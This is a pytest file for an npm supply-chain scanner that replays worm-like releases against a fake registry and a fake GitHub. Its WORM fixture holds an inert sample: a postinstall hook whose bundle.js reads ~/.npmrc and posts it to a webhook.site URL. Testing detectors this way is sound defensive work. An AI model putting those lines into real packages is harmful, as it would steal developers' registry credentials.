"""End-to-end replays against a fake registry and a fake GitHub."""

import io
import json
import tarfile

from helpers import FakeWeb, integrity, package_json

from suplens import http, report
from suplens.check import check_release
from suplens.findings import Severity

CLEAN = {"package.json": package_json(), "index.js": "module.exports = (s) => s.padStart(2);\n"}

# Shaped like the 2025-2026 npm worms: a new postinstall hook runs a bundled file that is not in
# the repository, reads ~/.npmrc and ships it to a webhook. Inert: these are just strings.
WORM = {
    "package.json": package_json(scripts={"postinstall": "node bundle.js"}),
    "index.js": CLEAN["index.js"],
    "bundle.js": (
        "const t = require('fs').readFileSync(process.env.HOME + '/.npmrc');\n"
        "require('https').request('https://webhook.site/x').end(t);\n"
    ),
}


def _web():
    web = FakeWeb()
    web.publish("widget", {"1.0.0": CLEAN, "1.0.1": WORM}, git_heads={"1.0.1": "f00d"})
    web.repo_archive("acme/widget", "v1.0.0", CLEAN)
    # The attacker published from a stolen token: no commit f00d and no v1.0.1 tag upstream.
    return web


def test_replay_worm_release_is_suspicious():
    result = check_release("widget", "1.0.1", fetch=_web())
    rules = {f.rule for f in result.findings}
    assert result.verdict == "suspicious"
    assert {
        "install-script",
        "credential-files",
        "exfiltration-shape",
        "release-commit-missing",
        "no-source-ref",
    } <= rules


def test_worm_detected_against_source_when_tag_exists():
    web = _web()
    web.repo_archive("acme/widget", "v1.0.1", CLEAN)
    result = check_release("widget", "1.0.1", previous="1.0.0", fetch=web)
    rules = {f.rule for f in result.findings if "repository" in f.message or "v1.0.1" in f.message}
    assert {"install-script", "file-not-in-repo"} <= rules


def test_clean_release_is_ok():
    web = FakeWeb()
    v2 = {**CLEAN, "index.js": CLEAN["index.js"] + "// faster\n"}
    web.publish("widget", {"1.0.0": CLEAN, "1.0.1": v2})
    web.repo_archive("acme/widget", "v1.0.1", v2)
    result = check_release("widget", "1.0.1", fetch=web)
    assert result.verdict == "ok", result.findings


def test_reports():
    result = check_release("widget", "1.0.1", fetch=_web())
    data = json.loads(report.to_json(result))
    assert data["verdict"] == "suspicious"
    assert data["findings"][0]["severity"] == "high"
    text = report.to_text(result)
    assert text.startswith("widget@1.0.1") and "SUSPICIOUS" in text


def test_source_failure_makes_the_check_incomplete():
    web = FakeWeb()
    v2 = {**CLEAN, "index.js": CLEAN["index.js"] + "// faster\n"}
    web.publish("widget", {"1.0.0": CLEAN, "1.0.1": v2})

    def fetch(url):
        if "codeload" in url:
            raise http.HTTPError(url, 403, "Forbidden")
        return web(url)

    result = check_release("widget", "1.0.1", fetch=fetch)
    assert result.verdict == "ok" and not result.complete
    assert "403" in result.errors[0]
    data = json.loads(report.to_json(result))
    assert data["complete"] is False and data["errors"]
    assert "INCOMPLETE" in report.to_text(result)


def test_findings_survive_a_source_failure():
    web = _web()

    def fetch(url):
        if "codeload" in url:
            raise http.HTTPError(url, 500, "Server Error")
        return web(url)

    result = check_release("widget", "1.0.1", fetch=fetch)
    assert result.verdict == "suspicious" and not result.complete


def test_explicit_previous_is_reported():
    web = FakeWeb()
    web.publish("widget", {"1.0.0": CLEAN, "1.1.0": CLEAN, "1.2.0": CLEAN})
    result = check_release("widget", "1.2.0", previous="1.0.0", compare_source=False, fetch=web)
    assert result.release.previous_version == "1.1.0"
    assert json.loads(report.to_json(result))["previous_version"] == "1.0.0"
    assert "compared with 1.0.0" in report.to_text(result)


def test_previous_release_failure_still_compares_with_source():
    web = _web()
    web.repo_archive("acme/widget", "v1.0.1", CLEAN)
    old_tarball = "https://registry.npmjs.org/widget/-/widget-1.0.0.tgz"

    def fetch(url):
        if url == old_tarball:
            raise http.HTTPError(url, 503, "Service Unavailable")
        return web(url)

    result = check_release("widget", "1.0.1", fetch=fetch)
    assert not result.complete and "previous release 1.0.0" in result.errors[0]
    # The repository comparison still ran and caught the worm.
    assert {"install-script", "file-not-in-repo"} <= {f.rule for f in result.findings}
    assert result.verdict == "suspicious"


def test_unknown_previous_version_is_incomplete():
    web = FakeWeb()
    web.publish("widget", {"1.0.0": CLEAN, "1.0.1": CLEAN})
    result = check_release("widget", "1.0.1", previous="0.9.9", compare_source=False, fetch=web)
    assert result.verdict == "ok" and not result.complete


def test_typo_in_ref_is_incomplete_not_ok():
    web = FakeWeb()
    web.publish("widget", {"1.0.0": CLEAN, "1.0.1": CLEAN})
    web.repo_archive("acme/widget", "v1.0.1", CLEAN)
    result = check_release("widget", "1.0.1", ref="v1.0.l", fetch=web)
    assert not result.complete and "not found" in result.errors[0]


def test_maintainer_mode_raises_untraceable_releases():
    web = FakeWeb()
    v2 = {**CLEAN, "index.js": CLEAN["index.js"] + "// faster\n"}
    web.publish("widget", {"1.0.0": CLEAN, "1.0.1": v2}, git_heads={"1.0.1": "beef"})
    # Neither the gitHead commit nor any tag exists upstream.
    plain = {f.rule: f.severity for f in check_release("widget", "1.0.1", fetch=web).findings}
    strict = {
        f.rule: f.severity
        for f in check_release("widget", "1.0.1", fetch=web, maintainer=True).findings
    }
    assert plain["release-commit-missing"] == Severity.MEDIUM
    assert plain["no-source-ref"] == Severity.LOW
    assert strict["release-commit-missing"] == Severity.HIGH
    assert strict["no-source-ref"] == Severity.HIGH


def test_maintainer_mode_untraceable_release_is_suspicious():
    # A clean-looking tarball republished from a stolen token: no gitHead, no tag.
    web = FakeWeb()
    web.publish("widget", {"1.0.0": CLEAN, "1.0.1": CLEAN})
    assert check_release("widget", "1.0.1", fetch=web, maintainer=True).verdict == "suspicious"
    assert check_release("widget", "1.0.1", fetch=web).verdict == "ok"


def test_tarball_anomalies_are_findings():
    web = FakeWeb()
    web.publish("widget", {"1.0.0": CLEAN, "1.0.1": CLEAN})
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as tar:
        for path, content in [("package/index.js", b"a"), ("package/index.js", b"b")]:
            info = tarfile.TarInfo(path)
            info.size = len(content)
            tar.addfile(info, io.BytesIO(content))
    tgz = buf.getvalue()
    url = "https://registry.npmjs.org/widget/-/widget-1.0.1.tgz"
    web.routes[url] = tgz
    packument_url = "https://registry.npmjs.org/widget"
    data = json.loads(web.routes[packument_url])
    data["versions"]["1.0.1"]["dist"]["integrity"] = integrity(tgz)
    web.routes[packument_url] = json.dumps(data).encode()
    result = check_release("widget", "1.0.1", compare_source=False, fetch=web)
    found = {f.rule: f for f in result.findings}
    assert "duplicate" in found["tarball-anomaly"].evidence[0]
    assert result.verdict == "review"
